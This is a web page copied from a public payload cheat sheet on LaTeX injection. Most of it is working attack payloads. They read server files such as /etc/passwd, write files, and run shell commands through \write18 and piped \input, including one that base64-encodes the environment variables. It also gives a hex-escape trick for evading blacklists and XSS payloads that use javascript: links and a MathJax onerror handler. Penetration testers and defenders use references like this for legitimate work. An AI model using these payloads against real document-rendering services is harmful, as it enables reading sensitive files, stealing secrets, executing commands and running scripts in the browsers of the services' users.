# LaTeX Injection

Source page: https://hexbrainai.com/payloads/LaTeX%20Injection

## Overview

> LaTeX Injection is a type of injection attack where malicious content is injected into LaTeX documents. LaTeX is widely used for document preparation and typesetting, particularly in academia, for producing high-quality scientific and mathematical documents. Due to its powerful scripting capabilities, LaTeX can be exploited by attackers to execute arbitrary commands if proper safeguards are not in place.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/LaTeX%20Injection/README.md#latex-injection

## File Manipulation > Read File

Attackers can read the content of sensitive files on the server.

Read file and interpret the LaTeX code in it:

tex
2 lines
Copy

```
\input{/etc/passwd}
\include{somefile} # load .tex file (somefile.tex)
```

Read single lined file:

tex
5 lines
Copy

```
\newread\file
\openin\file=/etc/issue
\read\file to\line
\text{\line}
\closein\file
```

Read multiple lined file:

tex
8 lines
Copy

```
\lstinputlisting{/etc/passwd}
\newread\file
\openin\file=/etc/passwd
\loop\unless\ifeof\file
    \read\file to\fileline
    \text{\fileline}
\repeat
\closein\file
```

Read text file,
without
interpreting the content, it will only paste raw file content:

tex
2 lines
Copy

```
\usepackage{verbatim}
\verbatiminput{/etc/passwd}
```

If injection point is past document header (
\usepackage
cannot be used), some control
characters can be deactivated in order to use
\input
on file containing
$
,
#
,
_
,
&
, null bytes, ... (eg. perl scripts).

tex
5 lines
Copy

```
\catcode `\$=12
\catcode `\#=12
\catcode `\_=12
\catcode `\&=12
\input{path_to_script.pl}
```

To bypass a blacklist try to replace one character with it's unicode hex value.

- ^^41 represents a capital A
- ^^7e represents a tilde (~) note that the ‘e’ must be lower case

tex
Copy

```
\lstin^^70utlisting{/etc/passwd}
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/LaTeX%20Injection/README.md#read-file

## File Manipulation > Write File

Write single lined file:

tex
6 lines
Copy

```
\newwrite\outfile
\openout\outfile=cmd.tex
\write\outfile{Hello-world}
\write\outfile{Line 2}
\write\outfile{I like trains}
\closeout\outfile
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/LaTeX%20Injection/README.md#write-file

## Command Execution

The output of the command will be redirected to stdout, therefore you need to use a temp file to get it.

tex
2 lines
Copy

```
\immediate\write18{id > output}
\input{output}
```

If you get any LaTex error, consider using base64 to get the result without bad characters (or use
\verbatiminput
):

tex
2 lines
Copy

```
\immediate\write18{env | base64 > test.tex}
\input{text.tex}
```

tex
2 lines
Copy

```
\input|ls|base64
\input{|"/bin/hostname"}
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/LaTeX%20Injection/README.md#command-execution

## Cross Site Scripting

From
@EdOverflow

tex
2 lines
Copy

```
\url{javascript:alert(1)}
\href{javascript:alert(1)}{placeholder}
```

In
mathjax

tex
Copy

```
\unicode{<img src=1 onerror="<ARBITRARY_JS_CODE>">}
```

Sources:
- https://twitter.com/intigriti/status/1101509684614320130
- https://docs.mathjax.org/en/latest/input/tex/extensions/unicode.html
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/LaTeX%20Injection/README.md#cross-site-scripting
